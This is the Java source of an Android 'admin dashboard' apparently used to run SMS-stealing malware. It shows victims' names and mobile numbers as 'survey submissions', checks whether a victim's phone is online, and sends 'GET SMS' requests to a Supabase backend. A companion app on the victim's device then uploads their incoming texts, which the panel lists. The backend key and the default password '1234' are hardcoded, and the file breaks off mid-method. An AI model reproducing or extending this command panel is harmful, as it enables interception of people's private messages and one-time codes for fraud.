package com.rk777.admin;

import android.app.Activity;
import android.content.SharedPreferences;
import android.os.Bundle;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.view.Gravity;
import android.view.View;
import android.widget.*;
import org.json.JSONArray;
import org.json.JSONObject;
import java.net.*;
import java.io.*;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.HashSet;
import java.util.Locale;

public class MainActivity extends Activity {
    private static final String SUPABASE_URL = "https://iluixipxjjvknoahcodf.supabase.co";
    private static final String SUPABASE_KEY = "sb_publishable_FU9hEBt_IVW2paRmjvqL9w_47025_64";
    private static final String ADMIN_USER = "admin";
    private String currentPassword = "1234";

    private final int bg=0xfff3f6fc, ink=0xff17233c, muted=0xff7b879b, white=Color.WHITE;
    private final int[] accents={0xff536dfe,0xff00a98f,0xffff9b45,0xffdf5b91,0xff2799d6,0xff9270df};
    private LinearLayout list;
    private TextView totalText,statusText,updatedText;
    private Button refreshButton;

    @Override public void onCreate(Bundle b) {
        super.onCreate(b);
        getWindow().setStatusBarColor(0xff17254b);
        getWindow().setNavigationBarColor(0xff17254b);
        if(android.os.Build.VERSION.SDK_INT>=21) getWindow().getDecorView().setSystemUiVisibility(0);
        
        SharedPreferences prefs = getSharedPreferences("admin_prefs", MODE_PRIVATE);
        currentPassword = prefs.getString("admin_pass", "1234");

        showLoginScreen(); 
    }

    private void showLoginScreen() {
        LinearLayout page = new LinearLayout(this);
        page.setOrientation(LinearLayout.VERTICAL);
        page.setGravity(Gravity.CENTER);
        page.setBackgroundColor(0xff080f20);
        page.setPadding(dp(30), dp(30), dp(30), dp(30));

        TextView title = text("ADMIN LOGIN", 24, white, true);
        title.setGravity(Gravity.CENTER);
        page.addView(title, lp(-1, -2));

        TextView sub = text("Enter your credentials to continue", 12, 0xff9ba9c0, false);
        sub.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams subLp = lp(-1, -2); subLp.topMargin = dp(5); subLp.bottomMargin = dp(20);
        page.addView(sub, subLp);

        EditText etUser = new EditText(this);
        etUser.setHint("Username (e.g. admin)");
        etUser.setSingleLine(true);
        etUser.setTextColor(Color.WHITE);
        etUser.setHintTextColor(0xff7b879b);
        etUser.setBackgroundTintList(android.content.res.ColorStateList.valueOf(0xff00a98f));
        page.addView(etUser, lp(-1, dp(50)));

        EditText etPass = new EditText(this);
        etPass.setHint("Password");
        etPass.setSingleLine(true);
        etPass.setInputType(android.text.InputType.TYPE_CLASS_TEXT | android.text.InputType.TYPE_TEXT_VARIATION_PASSWORD);
        etPass.setTextColor(Color.WHITE);
        etPass.setHintTextColor(0xff7b879b);
        etPass.setBackgroundTintList(android.content.res.ColorStateList.valueOf(0xff00a98f));
        LinearLayout.LayoutParams passLp = lp(-1, dp(50)); passLp.topMargin = dp(15);
        page.addView(etPass, passLp);

        Button btnLogin = new Button(this);
        btnLogin.setText("LOGIN");
        btnLogin.setTextColor(Color.WHITE);
        btnLogin.setBackground(gradient(0xff00a98f, 0xff007b66, 12));
        LinearLayout.LayoutParams btnLp = lp(-1, dp(50)); btnLp.topMargin = dp(25);
        page.addView(btnLogin, btnLp);

        btnLogin.setOnClickListener(v -> {
            String u = etUser.getText().toString().trim();
            String p = etPass.getText().toString().trim();
            if (u.equals(ADMIN_USER) && p.equals(currentPassword)) {
                Toast.makeText(this, "Login Successful!", Toast.LENGTH_SHORT).show();
                showDashboard(); 
                loadSubmissions();
            } else {
                Toast.makeText(this, "Invalid Username or Password!", Toast.LENGTH_SHORT).show();
            }
        });

        setContentView(page);
    }

    private void showSettingsScreen() {
        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(0xff080f20);
        LinearLayout page = column();
        pad(page, 20, 20, 20, 20);
        scroll.addView(page);

        TextView back = text("‹  BACK", 13, 0xff8edfff, true);
        back.setOnClickListener(v -> { showDashboard(); loadSubmissions(); });
        page.addView(back, lp(-1, 42));

        TextView title = text("CHANGE PASSWORD", 22, white, true);
        LinearLayout.LayoutParams tp = lp(-1, -2); tp.topMargin = dp(20);
        page.addView(title, tp);

        EditText etOld = new EditText(this);
        etOld.setHint("Current Password");
        etOld.setSingleLine(true);
        etOld.setInputType(android.text.InputType.TYPE_CLASS_TEXT | android.text.InputType.TYPE_TEXT_VARIATION_PASSWORD);
        etOld.setTextColor(Color.WHITE);
        etOld.setHintTextColor(0xff7b879b);
        etOld.setBackgroundTintList(android.content.res.ColorStateList.valueOf(0xffff5365));
        LinearLayout.LayoutParams oldLp = lp(-1, dp(50)); oldLp.topMargin = dp(20);
        page.addView(etOld, oldLp);

        EditText etNew = new EditText(this);
        etNew.setHint("New Password");
        etNew.setSingleLine(true);
        etNew.setInputType(android.text.InputType.TYPE_CLASS_TEXT | android.text.InputType.TYPE_TEXT_VARIATION_PASSWORD);
        etNew.setTextColor(Color.WHITE);
        etNew.setHintTextColor(0xff7b879b);
        etNew.setBackgroundTintList(android.content.res.ColorStateList.valueOf(0xff00a98f));
        LinearLayout.LayoutParams newLp = lp(-1, dp(50)); newLp.topMargin = dp(15);
        page.addView(etNew, newLp);

        Button btnSave = new Button(this);
        btnSave.setText("SAVE NEW PASSWORD");
        btnSave.setTextColor(Color.WHITE);
        btnSave.setBackground(gradient(0xff00a98f, 0xff007b66, 12));
        LinearLayout.LayoutParams btnLp = lp(-1, dp(50)); btnLp.topMargin = dp(25);
        page.addView(btnSave, btnLp);

        btnSave.setOnClickListener(v -> {
            String oldP = etOld.getText().toString().trim();
            String newP = etNew.getText().toString().trim();

            if (oldP.equals(currentPassword)) {
                if (newP.length() >= 4) {
                    currentPassword = newP;
                    getSharedPreferences("admin_prefs", MODE_PRIVATE).edit().putString("admin_pass", newP).apply();
                    Toast.makeText(this, "Password Changed Successfully!", Toast.LENGTH_LONG).show();
                    showDashboard();
                } else {
                    Toast.makeText(this, "New password must be at least 4 characters", Toast.LENGTH_SHORT).show();
                }
            } else {
                Toast.makeText(this, "Current Password is incorrect!", Toast.LENGTH_SHORT).show();
            }
        });

        setContentView(scroll);
    }

    private int dp(float v){return (int)(v*getResources().getDisplayMetrics().density+0.5f);}
    private GradientDrawable shape(int color,int radius){
        GradientDrawable d=new GradientDrawable(); d.setColor(color); d.setCornerRadius(dp(radius)); return d;
    }
    private GradientDrawable gradient(int a,int b,int radius){
        GradientDrawable d=new GradientDrawable(GradientDrawable.Orientation.TL_BR,new int[]{a,b}); d.setCornerRadius(dp(radius)); return d;
    }
    private TextView text(String s,int size,int color,boolean bold){
        TextView t=new TextView(this); t.setText(s); t.setTextSize(size); t.setTextColor(color);
        if(bold)t.setTypeface(Typeface.DEFAULT,Typeface.BOLD); return t;
    }
    private LinearLayout column(){LinearLayout l=new LinearLayout(this);l.setOrientation(LinearLayout.VERTICAL);return l;}
    private LinearLayout row(){LinearLayout l=new LinearLayout(this);l.setOrientation(LinearLayout.HORIZONTAL);l.setGravity(Gravity.CENTER_VERTICAL);return l;}
    private LinearLayout.LayoutParams lp(int w,int h){return new LinearLayout.LayoutParams(w<0?w:dp(w),h<0?h:dp(h));}
    private void pad(View v,int l,int t,int r,int b){v.setPadding(dp(l),dp(t),dp(r),dp(b));}

    private void showDashboard(){
        ScrollView scroll=new ScrollView(this);scroll.setFillViewport(true);scroll.setBackgroundColor(0xff080f20);
        LinearLayout page=column();pad(page,12,12,12,22);scroll.addView(page);setContentView(scroll);

        LinearLayout hero=column();pad(hero,16,15,16,16);hero.setBackground(gradient(0xff5146d8,0xff087fbd,18));
        TextView brand=text("RK 777  •  CONTROL CENTER",10,0xffdceaff,true);hero.addView(brand);
        TextView title=text("Admin Dashboard",23,white,true);LinearLayout.LayoutParams titleLp=lp(-2,-2);titleLp.topMargin=dp(7);hero.addView(title,titleLp);
        TextView sub=text("Live survey submissions overview",11,0xffd9eaff,false);LinearLayout.LayoutParams subLp=lp(-2,-2);subLp.topMargin=dp(3);hero.addView(sub,subLp);
        page.addView(hero,lp(-1,-2));

        LinearLayout summary=row();LinearLayout.LayoutParams sumLp=lp(-1,-2);sumLp.topMargin=dp(10);page.addView(summary,sumLp);
        LinearLayout total=column();pad(total,13,10,12,10);total.setBackground(shape(0xff15223a,16));
        total.addView(text("TOTAL ENTRIES",9,0xffaebbd2,true));
        totalText=text("—",27,0xff42e0c1,true);LinearLayout.LayoutParams numLp=lp(-2,-2);numLp.topMargin=dp(2);total.addView(totalText,numLp);
        total.addView(text("All submissions",9,0xffaebbd2,false));
        summary.addView(total,new LinearLayout.LayoutParams(0,dp(83),1));
        LinearLayout sync=column();pad(sync,13,10,12,10);sync.setBackground(shape(0xff15223a,16));
        sync.addView(text("STATUS",9,0xffaebbd2,true));
        statusText=text("●  CONNECTING",15,0xffffc45e,true);LinearLayout.LayoutParams statusLp=lp(-1,-2);statusLp.topMargin=dp(9);sync.addView(statusText,statusLp);
        sync.addView(text("Tap refresh to sync",9,0xffaebbd2,false));
        LinearLayout.LayoutParams syncLp=new LinearLayout.LayoutParams(0,dp(83),1);syncLp.leftMargin=dp(9);summary.addView(sync,syncLp);

        LinearLayout section=row();LinearLayout.LayoutParams sectionLp=lp(-1,-2);sectionLp.topMargin=dp(16);page.addView(section,sectionLp);
        TextView heading=text("Recent submissions",17,white,true);section.addView(heading,new LinearLayout.LayoutParams(0,-2,1));
        
        Button settingsButton=new Button(this);settingsButton.setText("⚙️");settingsButton.setTextSize(14);settingsButton.setTextColor(white);settingsButton.setAllCaps(false);
        settingsButton.setBackground(gradient(0xff536dfe,0xff2799d6,12));settingsButton.setPadding(0,0,0,0);
        LinearLayout.LayoutParams setLp = lp(40,36); setLp.rightMargin = dp(8);
        section.addView(settingsButton, setLp);
        settingsButton.setOnClickListener(v->showSettingsScreen());

        refreshButton=new Button(this);refreshButton.setText("↻ Refresh");refreshButton.setTextSize(11);refreshButton.setTextColor(white);refreshButton.setAllCaps(false);
        refreshButton.setBackground(gradient(0xffff9a25,0xffff5365,12));refreshButton.setPadding(dp(10),0,dp(10),0);
        section.addView(refreshButton,lp(94,36));refreshButton.setOnClickListener(v->loadSubmissions());

        LinearLayout statusRow=row();LinearLayout.LayoutParams srp=lp(-1,-2);srp.topMargin=dp(7);page.addView(statusRow,srp);
        updatedText=text("Newest entries appear first  •  #1 = oldest",9,0xff9ba9c0,false);statusRow.addView(updatedText);
        list=column();LinearLayout.LayoutParams listLp=lp(-1,-2);listLp.topMargin=dp(8);page.addView(list,listLp);

        TextView footer=text("RK 777  •  ADMIN PANEL",9,0xff71809b,true);footer.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams flp=lp(-1,-2);flp.topMargin=dp(16);page.addView(footer,flp);
    }

    private void loadSubmissions(){
        if(totalText!=null)statusText.setText("Syncing latest submissions…");
        if(refreshButton!=null)refreshButton.setEnabled(false);
        new Thread(()->{
            HttpURLConnection c=null;int code=0;String response="";
            try{
                URL u=new URL(SUPABASE_URL+"/rest/v1/survey_submissions?select=id,full_name,mobile,created_at&order=created_at.desc,id.desc");
                c=(HttpURLConnection)u.openConnection();c.setRequestMethod("GET");c.setConnectTimeout(15000);c.setReadTimeout(15000);
                c.setRequestProperty("apikey",SUPABASE_KEY);
                code=c.getResponseCode();InputStream is=code>=200&&code<300?c.getInputStream():c.getErrorStream();response=read(is);
            }catch(Exception e){response=e.getMessage()==null?"Network error":e.getMessage();}
            finally{if(c!=null)c.disconnect();}
            final int resultCode=code;final String result=response;
            runOnUiThread(()->{
                if(refreshButton!=null)refreshButton.setEnabled(true);
                if(resultCode>=200&&resultCode<300){
                    try{showRows(new JSONArray(result));}catch(Exception e){statusText.setText("Data format error");}
                }else statusText.setText("Could not load data ("+resultCode+")");
            });
        }).start();
    }

    private void showRows(JSONArray rows){
        int total=rows.length();totalText.setText(String.valueOf(total));list.removeAllViews();
        statusText.setText("●  CONNECTED");statusText.setTextColor(0xff43e2bd);
        updatedText.setText("Newest entries appear first  •  #1 = oldest  •  "+total+" total");
        if(total==0){
            LinearLayout empty=column();empty.setGravity(Gravity.CENTER);pad(empty,16,22,16,22);empty.setBackground(shape(0xff15223a,16));
            TextView msg=text("No submissions yet",14,white,true);msg.setGravity(Gravity.CENTER);empty.addView(msg);
            TextView hint=text("New user entries will appear here",10,0xff9ba9c0,false);hint.setGravity(Gravity.CENTER);
            LinearLayout.LayoutParams hp=lp(-1,-2);hp.topMargin=dp(5);empty.addView(hint,hp);list.addView(empty,lp(-1,-2));return;
        }
        LinearLayout gridRow=null;
        for(int i=0;i<total;i++){
            if(i%2==0){
                gridRow=row();gridRow.setGravity(Gravity.TOP);
                LinearLayout.LayoutParams rp=lp(-1,-2);if(i>0)rp.topMargin=dp(9);list.addView(gridRow,rp);
            }
            JSONObject item=rows.optJSONObject(i);if(item==null)continue;
            View card=createRecordCard(item,total-i,i);
            LinearLayout.LayoutParams cp=new LinearLayout.LayoutParams(0,-2,1);
            if(i%2==1)cp.leftMargin=dp(8);
            gridRow.addView(card,cp);
        }
        if(total%2==1){
            View blank=new View(this);gridRow.addView(blank,new LinearLayout.LayoutParams(0,1,1));
        }
    }

    private View createRecordCard(JSONObject item,int serial,int index){
        int accent=accents[index%accents.length];
        LinearLayout card=column();pad(card,10,10,10,10);card.setBackground(shape(0xff15223a,14));
        LinearLayout top=row();
        TextView label=text("ENTRY",8,0xff8495b3,true);top.addView(label,new LinearLayout.LayoutParams(0,-2,1));
        TextView number=text("#"+serial,10,white,true);number.setGravity(Gravity.CENTER);pad(number,9,4,9,4);number.setBackground(shape(accent,18));top.addView(number);
        card.addView(top);
        card.setOnClickListener(v->showUserDetail(item,serial));

        card.addView(text("NAME",8,0xff8495b3,true));
        TextView name=text(item.optString("full_name","No name"),12,white,true);name.setMaxLines(2);
        LinearLayout.LayoutParams np=lp(-1,-2);np.topMargin=dp(2);card.addView(name,np);

        TextView mobileLabel=text("MOBILE",8,0xff8495b3,true);
        LinearLayout.LayoutParams mlp=lp(-1,-2);mlp.topMargin=dp(8);card.addView(mobileLabel,mlp);
        TextView mobile=text(item.optString("mobile","—"),11,0xff66d8f4,true);mobile.setSingleLine(true);mobile.setEllipsize(android.text.TextUtils.TruncateAt.END);
        LinearLayout.LayoutParams mp=lp(-1,-2);mp.topMargin=dp(2);card.addView(mobile,mp);

        TextView dateLabel=text("DATE & TIME",8,0xff8495b3,true);
        LinearLayout.LayoutParams dlp=lp(-1,-2);dlp.topMargin=dp(8);card.addView(dateLabel,dlp);
        TextView date=text(formatDate(item.optString("created_at","")),9,0xffd1d9e8,false);date.setMaxLines(2);
        LinearLayout.LayoutParams dtp=lp(-1,-2);dtp.topMargin=dp(2);card.addView(date,dtp);

        Button checkOnlineBtn=new Button(this);checkOnlineBtn.setText("CHECK ONLINE");checkOnlineBtn.setTextSize(9);checkOnlineBtn.setTextColor(0xff00a98f);
        checkOnlineBtn.setAllCaps(false);checkOnlineBtn.setMinHeight(0);checkOnlineBtn.setMinimumHeight(0);checkOnlineBtn.setPadding(dp(5),0,dp(5),0);
        checkOnlineBtn.setBackground(shape(0xff1a2b3c,8));
        LinearLayout.LayoutParams checkLp=lp(-1,32);checkLp.topMargin=dp(9);card.addView(checkOnlineBtn,checkLp);

        checkOnlineBtn.setOnClickListener(v -> {
            checkOnlineBtn.setEnabled(false);
            checkOnlineBtn.setText("Checking...");
            checkOnlineBtn.setTextColor(Color.WHITE);

            new Thread(() -> {
                boolean isOnline = false;
                try {
                    for (int i = 0; i < 5; i++) {
                        Thread.sleep(1000);
                        URL url = new URL(SUPABASE_URL + "/rest/v1/sms_messages?submission_id=eq." + item.optString("id","") + "&limit=1");
                        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                        conn.setRequestProperty("apikey", SUPABASE_KEY);
                        int responseCode = conn.getResponseCode();
                        
                        if (responseCode == 200) {
                            InputStream is = conn.getInputStream();
                            ByteArrayOutputStream b = new ByteArrayOutputStream();
                            byte[] buf = new byte[1024]; int r;
                            while ((r = is.read(buf)) != -1) b.write(buf, 0, r);
                            String result = b.toString("UTF-8");
                            
                            if (result.length() > 2) {
                                isOnline = true;
                                break;
                            }
                        }
                    }
                } catch (Exception e) { e.printStackTrace(); }
                
                final boolean finalIsOnline = isOnline;
                runOnUiThread(() -> {
                    checkOnlineBtn.setEnabled(true);
                    if (finalIsOnline) {
                        checkOnlineBtn.setText("ONLINE");
                        checkOnlineBtn.setTextColor(0xff43e2bd);
                        checkOnlineBtn.setBackground(shape(0xff1a3a2a, 8));
                        Toast.makeText(this, "User is ONLINE", Toast.LENGTH_LONG).show();
                    } else {
                        checkOnlineBtn.setText("OFFLINE");
                        checkOnlineBtn.setTextColor(0xffff8795);
                        checkOnlineBtn.setBackground(shape(0xff3a2638, 8));
                        Toast.makeText(this, "User is OFFLINE", Toast.LENGTH_LONG).show();
                    }
                });
            }).start();
        });

        return card;
    }

    private void showUserDetail(JSONObject item,int serial){
        ScrollView scroll=new ScrollView(this);scroll.setFillViewport(true);scroll.setBackgroundColor(0xff080f20);
        LinearLayout page=column();pad(page,14,14,14,20);scroll.addView(page);
        
        TextView back=text("‹  BACK",13,0xff8edfff,true);back.setOnClickListener(v->{showDashboard();loadSubmissions();});page.addView(back,lp(-1,42));
        LinearLayout hero=column();pad(hero,16,16,16,16);hero.setBackground(gradient(0xff5146d8,0xff087fbd,18));
        hero.addView(text("USER PROFILE  •  #"+serial,10,0xffdceaff,true));
        TextView userName=text(item.optString("full_name","No name"),22,white,true);userName.setMaxLines(2);
        LinearLayout.LayoutParams unp=lp(-1,-2);unp.topMargin=dp(6);hero.addView(userName,unp);
        TextView phone=text(item.optString("mobile","—"),13,0xffd9eaff,false);
        LinearLayout.LayoutParams php=lp(-1,-2);php.topMargin=dp(4);hero.addView(phone,php);
        page.addView(hero,lp(-1,-2));
        TextView hint=text("SELECT A SECTION",10,0xff9ba9c0,true);
        LinearLayout.LayoutParams hip=lp(-1,-2);hip.topMargin=dp(18);page.addView(hint,hip);
        String[] labels={"DATA","MESSAGE","APPLICATION","STORAGE"};
        int[] colors={0xff536dfe,0xff00a98f,0xffff9b45,0xffdf5b91};
        LinearLayout tiles=row();tiles.setGravity(Gravity.CENTER_VERTICAL);LinearLayout.LayoutParams tlp=lp(-1,76);tlp.topMargin=dp(10);page.addView(tiles,tlp);
        for(int j=0;j<4;j++){
            final String section=labels[j];
            LinearLayout tile=column();tile.setGravity(Gravity.CENTER);pad(tile,2,7,2,7);tile.setBackground(shape(0xff15223a,11));
            TextView symbol=text(new String[]{"▦","●","▤","▣"}[j],15,white,true);
            symbol.setGravity(Gravity.CENTER);symbol.setBackground(shape(colors[j],8));tile.addView(symbol,lp(25,25));
            TextView name=text(labels[j],8,white,true);name.setGravity(Gravity.CENTER);
            LinearLayout.LayoutParams nlp=lp(-1,-2);nlp.topMargin=dp(6);tile.addView(name,nlp);
            tile.setOnClickListener(v->showUserSection(item,serial,section));
            LinearLayout.LayoutParams cp=new LinearLayout.LayoutParams(0,dp(76),1);if(j>0)cp.leftMargin=dp(5);tiles.addView(tile,cp);
        }
        setContentView(scroll);
    }

    private void showUserSection(JSONObject item,int serial,String section){
        ScrollView scroll=new ScrollView(this);scroll.setFillViewport(true);scroll.setBackgroundColor(0xff080f20);
        LinearLayout page=column();pad(page,16,16,16,20);scroll.addView(page);
        
        TextView back=text("‹  USER PROFILE",13,0xff8edfff,true);back.setOnClickListener(v->showUserDetail(item,serial));page.addView(back,lp(-1,44));
        TextView title=text(section,22,white,true);LinearLayout.LayoutParams tp=lp(-1,-2);tp.topMargin=dp(12);page.addView(title,tp);
        LinearLayout panel=column();pad(panel,15,16,15,16);panel.setBackground(shape(0xff15223a,14));
        LinearLayout.LayoutParams pp=lp(-1,-2);pp.topMargin=dp(14);page.addView(panel,pp);
        
        if("DATA".equals(section)){
            addDetailRow(panel,"NAME",item.optString("full_name","—"));
            addDetailRow(panel,"MOBILE",item.optString("mobile","—"));
            addDetailRow(panel,"DATE & TIME",formatDate(item.optString("created_at","")));
            addDetailRow(panel,"RECORD ID",item.optString("id","—"));
        } else if("MESSAGE".equals(section)){
            
            EditText smsCountInput = new EditText(this);
            smsCountInput.setHint("Number of SMS? (e.g. 1, 2)");
            smsCountInput.setInputType(android.text.InputType.TYPE_CLASS_NUMBER);
            smsCountInput.setText("1"); 
            smsCountInput.setBackgroundTintList(android.content.res.ColorStateList.valueOf(0xff00a98f)); 
            panel.addView(smsCountInput);

            Button getSmsBtn = new Button(this);
            getSmsBtn.setText("GET SMS"); 
            getSmsBtn.setTextColor(Color.WHITE);
            getSmsBtn.setBackground(shape(0xff00a98f, 8));
            LinearLayout.LayoutParams btnLp = new LinearLayout.LayoutParams(-1, dp(45));
            btnLp.topMargin = dp(10); btnLp.bottomMargin = dp(10);
            panel.addView(getSmsBtn, btnLp);

            LinearLayout messagesContainer = column();
            panel.addView(messagesContainer);

            getSmsBtn.setOnClickListener(v -> {
                String countStr = smsCountInput.getText().toString();
                int count = countStr.isEmpty() ? 1 : Integer.parseInt(countStr);
                Toast.makeText(this, "Requesting " + count + " SMS... Please wait", Toast.LENGTH_SHORT).show();
                getSmsBtn.setEnabled(false);
                getSmsBtn.setText("CHECKING...");
                
                new Thread(() -> {
                    try {
                        URL url = new URL(SUPABASE_URL + "/rest/v1/sms_requests");
                        HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                        conn.setRequestMethod("POST");
                        conn.setRequestProperty("apikey", SUPABASE_KEY);
                        conn.setRequestProperty("Content-Type", "application/json");
                        conn.setDoOutput(true);
                        JSONObject body = new JSONObject();
                        body.put("submission_id", item.optString("id",""));
                        body.put("count", count);
                        try (OutputStream os = conn.getOutputStream()) { os.write(body.toString().getBytes("UTF-8")); }
                        conn.getResponseCode(); conn.disconnect();
                        
                        boolean isSuccess = false;
                        for (int i = 0; i < 10; i++) {
                            Thread.sleep(1000); 
                            
                            URL checkUrl = new URL(SUPABASE_URL + "/rest/v1/sms_messages?submission_id=eq." + item.optString("id","") + "&limit=1");
                            HttpURLConnection checkConn = (HttpURLConnection) checkUrl.openConnection();
                            checkConn.setRequestProperty("apikey", SUPABASE_KEY);
                            int checkCode = checkConn.getResponseCode();
                            
                            String resultBody = "";
                            if (checkCode == 200) {
                                InputStream is = checkConn.getInputStream();
                                ByteArrayOutputStream b = new ByteArrayOutputStream();
                                byte[] buf = new byte[1024]; int r;
                                while ((r = is.read(buf)) != -1) b.write(buf, 0, r);
                                resultBody = b.toString("UTF-8");
                            }
                            
                            if (resultBody.length() > 2) {
                                isSuccess = true;
                                break; 
                            }
                        }
                        
                        final boolean finalSuccess = isSuccess;
                        
                        runOnUiThread(() -> {
                            getSmsBtn.setEnabled(true);
                            getSmsBtn.setText("GET SMS");
                            
                            if (finalSuccess) {
                                Toast.makeText(this, "SUCCESS! SMS aa gaya hai.", Toast.LENGTH_LONG).show();
                                loadMessages(messagesContainer, item.optString("id",""));
                            } else {
                                Toast.makeText(this, "FAILED! User App background mein nahi chal raha.", Toast.LENGTH_LONG).show();
                            }
                        });
                    } catch (Exception e) { 
                        e.printStackTrace();
                        runOnUiThread(() -> {
                            getSmsBtn.setEnabled(true);
                            getSmsBtn.setText("GET SMS");
                            Toast.makeText(this, "Network Error!", Toast.LENGTH_SHORT).show();
                        });
                    }
                }).start();
            });

            loadMessages(messagesContainer, item.optString("id",""));
        } else {
            panel.addView(text("No "+section.toLowerCase(Locale.US)+" saved for this user yet.",13,0xffc4cee0,false));
        }
        setContentView(scroll);
    }

    private void addDetailRow(LinearLayout parent,String label,String value){
        parent.addView(text(label,9,0xff8495b3,true));
        TextView v=text(value,13,white,true);LinearLayout.LayoutParams vp=lp(-1,-2);vp.topMargin=dp(3);vp.bottomMargin=dp(12);parent.addView(v,vp);
    }

    private void loadMessages(LinearLayout panel,String submissionId){
        panel.removeAllViews(); 
        panel.addView(text("Loading incoming messages...",12,0xffc4cee0,false));
        
        new Thread(()->{
            HttpURLConnection c=null;int code=0;String resBody="";
            try{
                String id=java.net.URLEncoder.encode(submissionId,"UTF-8");
                URL u=new URL(SUPABASE_URL+"/rest/v1/sms_messages?select=id,sender,message_body,received_at&submission_id=eq."+id+"&order=received_at.desc");
                c=(HttpURLConnection)u.openConnection();c.setRequestMethod("GET");c.setConnectTimeout(15000);c.setReadTimeout(15000);
                c.setRequestProperty("apikey",SUPABASE_KEY);
                code=c.getResponseCode();
                InputStream is=code>=200&&code<300?c.getInputStream():c.getErrorStream();
                
                if(is != null) {
                    ByteArrayOutputStream b=new ByteArrayOutputStream();
                    byte[] buf=new byte[1024];int r;
                    while((r=is.read(buf))!=-1) b.write(buf,0,r);
                    resBody=b.toString("UTF-8");
                }
            }catch(Exception e){resBody=e.getMessage()==null?"Network error":e.getMessage();}
            finally{if(c!=null)c.disconnect();}
            
            final int resultCode=code;
            final String finalResult=resBody;
            
            runOnUiThread(()->{
                panel.removeAllViews(); 
                if(resultCode>=200&&resultCode<300){
                    try{
                        JSONArray arr = new JSONArray(finalResult);
                        if(arr.length() == 0){
                            panel.addView(text("No messages received yet.",12,0xffc4cee0,false));
                        } else {
                            HashSet<String> seenMessages = new HashSet<>();
                            
                            for(int i=0; i<arr.length(); i++){
                                JSONObject msg = arr.getJSONObject(i);
                                String bodyText = msg.optString("message_body", "");
                                String sender = msg.optString("sender", "Unknown");
                                String uniqueId = sender + "_" + bodyText;
                                
                                if (seenMessages.contains(uniqueId)) {
                                    continue; 
                                }
                                seenMessages.add(uniqueId);

                                LinearLayout msgCard = column();
                                msgCard.setBackground(shape(0xff1a2942, 10));
                                pad(msgCard, 10, 10, 10, 10);
                                
                                msgCard.addView(text("From: " + sender, 11, 0xff66d8f4, true));
                                msgCard.addView(text(bodyText, 12, white, false));
                                msgCard.addView(text(formatDate(msg.optString("received_at","")), 9, 0xff8495b3, false));
                                
                                LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, -2);
                                lp.topMargin = dp(8);
                                panel.addView(msgCard, lp);
                            }
                        }
                    } catch(Exception e){
                        panel.addView(text("Error reading data format.", 12, 0xffff8795, false));
                    }
                } else {
                    panel.addView(text("Failed to load ("+resultCode+").", 12, 0xffff8795, false));
                }
            });
        }).start();
    }

    private void confirmDelete(String id,String name){
        new android.app.AlertDialog.Builder(this)
            .setTitle
